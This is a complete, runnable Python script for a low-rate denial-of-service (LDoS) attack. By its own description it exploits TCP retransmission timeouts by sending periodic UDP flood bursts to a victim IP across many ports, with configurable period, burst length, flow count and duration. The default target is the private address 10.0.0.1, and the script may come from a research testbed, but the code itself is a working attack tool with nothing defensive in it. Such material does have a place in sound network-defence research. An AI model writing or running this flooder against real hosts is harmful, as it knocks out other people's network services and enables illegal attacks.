#!/usr/bin/env python3
"""
PLUTO Standard LDoS Attacker Script
===================================
Generates standard Low-Rate DoS (LDoS) attack bursts with fixed period (T) and
burst duration (L). Exploit TCP RTO vulnerability by flooding UDP bursts periodically.

Usage:
    python attacker_traffic.py --target 10.0.0.1 --duration 60 --t 1.0 --l 0.1 --flows 72
"""

import argparse
import os
import random
import socket
import sys
import time

VICTIM_IP = "10.0.0.1"
PKT_SZ    = 1400


def main():
    parser = argparse.ArgumentParser(description="PLUTO Standard LDoS Attacker Script")
    parser.add_argument("--target",   default=VICTIM_IP, help="Victim target IP (default: 10.0.0.1)")
    parser.add_argument("--t",        type=float, default=1.0, help="Fixed attack period T in seconds (default: 1.0s)")
    parser.add_argument("--l",        type=float, default=0.1, help="Fixed burst duration L in seconds (default: 0.1s)")
    parser.add_argument("--flows",    type=int, default=72, help="Number of attacker UDP ports/flows (default: 72)")
    parser.add_argument("--duration", type=int, default=60, help="Total attack duration in seconds (default: 60s)")
    parser.add_argument("--log",      default="/tmp/attacker_fixed.log", help="Log file path (default: /tmp/attacker_fixed.log)")
    args = parser.parse_args()

    out_file = None
    if args.log:
        log_dir = os.path.dirname(args.log)
        if log_dir and not os.path.exists(log_dir):
            os.makedirs(log_dir, exist_ok=True)
        try:
            if os.path.exists(args.log):
                os.remove(args.log)
        except OSError:
            pass
        out_file = open(args.log, "w", buffering=1)

    def log_print(msg):
        print(msg)
        sys.stdout.flush()
        if out_file:
            out_file.write(msg + "\n")
            out_file.flush()

    ports = list(range(9000, 9000 + args.flows))
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

    log_print(f"[ATTACKER-FIXED] Standard LDoS Attack -> {args.target}")
    log_print(f"[ATTACKER-FIXED] Parameters : T={args.t}s | L={args.l}s | Flows={args.flows} | Duration={args.duration}s")
    log_print(f"[ATTACKER-FIXED] Log File   : {args.log}\n")

    burst_n = 0
    start_time = time.time()

    try:
        while True:
            if args.duration > 0 and (time.time() - start_time) >= args.duration:
                log_print(f"[ATTACKER-FIXED] Reached duration limit ({args.duration}s). Stopping attack.")
                break

            t0 = time.time()
            cnt = 0
            while (time.time() - t0) < args.l:
                try:
                    sock.sendto(b"\x00" * PKT_SZ, (args.target, random.choice(ports)))
                    cnt += 1
                except Exception:
                    pass

            burst_n += 1
            dur = time.time() - t0
            log_print(f"[ATTACKER-FIXED] Burst #{burst_n:2d}: Sent {cnt:5d} UDP flood pkts in {dur:.3f}s (T={args.t}s, L={args.l}s)")

            gap = args.t - dur
            if gap > 0:
                time.sleep(gap)
    except KeyboardInterrupt:
        log_print("\n[ATTACKER-FIXED] Interrupted by user.")
    finally:
        sock.close()
        log_print("[ATTACKER-FIXED] Attack terminated.")
        if out_file:
            out_file.close()


if __name__ == "__main__":
    main()
